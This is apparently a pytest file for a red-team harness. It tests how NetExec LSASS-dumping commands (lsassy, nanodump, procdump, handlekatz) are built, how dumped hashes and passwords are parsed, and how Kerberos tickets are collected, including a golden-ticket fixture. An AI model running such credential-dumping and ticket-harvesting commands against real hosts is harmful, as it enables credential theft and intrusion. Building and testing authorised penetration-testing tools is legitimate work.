"""tools/lsass.py -- the per-method argv, the login mask + injection guard, and the credential parser
against BOTH NetExec output shapes (lsassy's space-separated line and nanodump/procdump/handlekatz's
colon-separated line), verified against the installed modules."""

from __future__ import annotations

import pytest

from turboharness.tools import lsass

# a credential cache as the engine reveals one: its first bytes are 05 04
CCACHE = __import__("base64").b64encode(b"\x05\x04not-a-real-cache").decode("ascii")


def _req(**kw):
    base = dict(host="10.213.77.10", username="Administrator", domain="corp.example", password="P@ss!")
    base.update(kw)
    return lsass.LsassRequest(**base)


# -- argv ---------------------------------------------------------------------------------------

@pytest.mark.parametrize("method", ["lsassy", "nanodump", "procdump", "handlekatz"])
def test_argv_per_method(method):
    argv = lsass.build_argv(_req(method=method))
    assert argv[:5] == ["nxc", "smb", "10.213.77.10", "-u", "Administrator"]
    assert argv[argv.index("-M") + 1] == method
    assert "-p" in argv and "-d" in argv


# -- output stays inside the job's workspace ---------------------------------------------------

@pytest.mark.parametrize("method, keys", [
    ("lsassy", []), ("nanodump", []), ("procdump", ["PROCDUMP_PATH"]),
    ("handlekatz", ["HANDLEKATZ_PATH", "DIR_RESULT"])])
def test_module_options_pin_the_workspace(method, keys):
    """The two modules that choose an output directory of their own are pointed at the workspace.
    The other two write under the temp dir / nxc's state directory, which the runner's environment
    already places there (runner.tool_env)."""
    options = lsass.module_options(method, "/job/ws")
    assert [option.split("=", 1)[0] for option in options] == keys
    for option in options:  # the module concatenates the value onto a file name: the slash is required
        assert option.endswith("=/job/ws/")
    argv = lsass.build_argv(_req(method=method), workdir="/job/ws")
    assert argv[argv.index("-M") + 2:] == sum((["-o", option] for option in options), [])


# -- cached Kerberos tickets: collected for the depot, never left on the runner ----------------

def _ccache(components, realm):
    """The opening of a ccache file as impacket writes it (krb5/ccache.py) -- the writer behind every
    ccache the runner handles: the version, a 12-byte header, then the cache's principal, with the
    realm BEFORE the components."""
    def field(value: str) -> bytes:
        return len(value.encode()).to_bytes(4, "big") + value.encode()
    return (b"\x05\x04\x00\x0c\x00\x01\x00\x08\xff\xff\xff\xff\x00\x00\x00\x00"
            + (1).to_bytes(4, "big") + len(components).to_bytes(4, "big")
            + field(realm) + b"".join(field(c) for c in components))


# The first 56 bytes of administrator.ccache, written by the installed ticketer.py (impacket
# 0.13.1) for a golden ticket forged with a throw-away key. A fixture from the real writer, so the
# reader is pinned to what the tools produce and not to what the format is assumed to be.
REAL_TICKETER_CCACHE_HEAD = bytes.fromhex(
    "05 04 00 0c 00 01 00 08 ff ff ff ff 00 00 00 00 00 00 00 01 00 00 00 01 00 00 00 0c"
    "43 4f 52 50 2e 45 58 41 4d 50 4c 45 00 00 00 0d 61 64 6d 69 6e 69 73 74 72 61 74 6f 72")


def test_ccache_client_is_read_from_the_file_not_its_name():
    assert lsass.ccache_client(REAL_TICKETER_CCACHE_HEAD) == ("administrator", "CORP.EXAMPLE")
    assert lsass.ccache_client(_ccache(["svc_sql"], "CORP.EXAMPLE")) == ("svc_sql", "CORP.EXAMPLE")
    assert lsass.ccache_client(_ccache(["bob", "admin"], "CORP.EXAMPLE")) == ("bob/admin", "CORP.EXAMPLE")
    assert lsass.ccache_client(b"") == ("", "")
    assert lsass.ccache_client(b"not a credential cache") == ("", "")
    assert lsass.ccache_client(_ccache(["bob"], "CORP.EXAMPLE")[:15]) == ("", "")  # truncated


def test_cached_tickets_in_the_workspace_are_collected(tmp_path):
    state = tmp_path / "nxc" / "modules" / "lsassy"  # where the lsassy module saves them
    state.mkdir(parents=True)
    name = "TicketCache_kerberos_CORP.EXAMPLE_svc_sql_krbtgt_CORP.EXAMPLE_0a1b2c3d_WIN10_20261208120000.ccache"
    data = _ccache(["svc_sql"], "CORP.EXAMPLE") + b"\x00" * 64
    (state / name).write_bytes(data)
    (state / (REAL_TICKETER_CCACHE_HEAD[:20].hex() + ".ccache")).write_bytes(REAL_TICKETER_CCACHE_HEAD)
    (state / "broken.ccache").write_bytes(b"\x05\x04")  # unreadable: still collected, left unlabelled
    (tmp_path / "elsewhere.kirbi").write_bytes(data)    # not a ccache: not a ticket we can use
    found = {f["ticket_name"]: f for f in lsass.collect_tickets(tmp_path)}
    assert [(f["account"], f["realm"]) for f in found.values() if f["account"]] == [
        ("administrator", "CORP.EXAMPLE"), ("svc_sql", "CORP.EXAMPLE")]
    assert found["broken.ccache"]["account"] == "" and len(found) == 3
    assert __import__("base64").b64decode(found[name]["ticket_b64"]) == data


def test_default_method_is_lsassy():
    assert _req().method is lsass.LsassMethod.lsassy


def test_local_auth_replaces_domain_flag():
    argv = lsass.build_argv(_req(domain=None, local_auth=True))
    assert "--local-auth" in argv and "-d" not in argv


def test_hash_login_uses_H_with_lm_nt_pair():
    argv = lsass.build_argv(_req(password=None, nt_hash="b" * 32))
    i = argv.index("-H")
    assert argv[i + 1] == lsass._BLANK_LM + ":" + "b" * 32


def test_mask_stars_the_secret():
    r = _req(password="SuperSecret1!")
    assert "SuperSecret1!" not in " ".join(lsass.build_argv(r, mask=True))
    assert "********" in lsass.build_argv(r, mask=True)
    assert "SuperSecret1!" not in lsass.render_command(r)


def test_machine_account_login_allowed():
    # a machine-account login ("$") is validated and exec'd shell-free, exempt from the structural guard
    argv = lsass.build_argv(_req(username="WS01$", domain="corp.example"))
    assert "WS01$" in argv


# -- validation ---------------------------------------------------------------------------------

def test_requires_exactly_one_secret():
    with pytest.raises(ValueError):
        _req(nt_hash="a" * 32)  # password + nt_hash
    with pytest.raises(ValueError):
        lsass.LsassRequest(host="10.0.0.1", username="x", domain="corp.example")  # none


def test_domainless_needs_local_auth():
    with pytest.raises(ValueError):
        _req(domain=None, local_auth=False)


def test_unknown_method_rejected():
    with pytest.raises(ValueError):
        _req(method="mimikatz")


# -- parser -------------------------------------------------------------------------------------

# lsassy: "DOMAIN\user secret" (space); no-cleartext secret is "lm:nt".
# nanodump/procdump/handlekatz: "DOMAIN\user:secret" (colon); secret is nthash or cleartext.
_SAMPLE = "\n".join([
    "SMB         10.213.77.10    445    WS01             [+] corp.example\\Administrator (Pwn3d!)",
    "SMB         10.213.77.10    445    WS01             corp.example\\Administrator "
    + lsass._BLANK_LM + ":31d6cfe0d16ae931b73c59d7e0c089c0",        # lsassy, space, lm:nt -> NT
    "SMB         10.213.77.10    445    WS01             corp.example\\alice Summer2024!",  # lsassy, plaintext
    "SMB         10.213.77.10    445    WS01             corp.example\\bob:aabbccddeeff00112233445566778899",  # colon, NT
    "SMB         10.213.77.10    445    WS01             corp.example\\carol:P@ssw0rd",     # colon, plaintext
    "SMB         10.213.77.10    445    WS01             corp.example\\WS01$:deadbeef00000000deadbeef00000000",  # machine -> dropped
])


def test_parse_handles_both_shapes_and_classifies():
    creds = lsass.parse_lsass(_SAMPLE)
    by = {c["account"]: c for c in creds}
    assert set(by) == {"Administrator", "alice", "bob", "carol"}  # WS01$ dropped
    assert by["Administrator"]["nt_hash"] == "31d6cfe0d16ae931b73c59d7e0c089c0"  # NT from lm:nt
    assert "password" not in by["Administrator"]
    assert by["alice"]["password"] == "Summer2024!" and "nt_hash" not in by["alice"]
    assert by["bob"]["nt_hash"] == "aabbccddeeff00112233445566778899"
    assert by["carol"]["password"] == "P@ssw0rd"
    assert all(c["realm"] == "corp.example" for c in creds)


def test_parse_dedups_and_ignores_status_lines():
    doubled = _SAMPLE + "\n" + "SMB  10.213.77.10  445  WS01  corp.example\\carol:P@ssw0rd"
    creds = lsass.parse_lsass(doubled)
    assert sum(1 for c in creds if c["account"] == "carol") == 1


def test_a_ticket_login_uses_nxc_s_flag_for_it():
    """nxc's ticket login is --use-kcache (it refuses to start unless KRB5CCNAME is set: nxc/netexec.py
    line 115). -k alone is Kerberos with a credential on the command line."""
    argv = lsass.build_argv(_req(password=None, use_ccache=True, ccache_b64=CCACHE))
    assert "--use-kcache" in argv and "-k" not in argv and "-p" not in argv
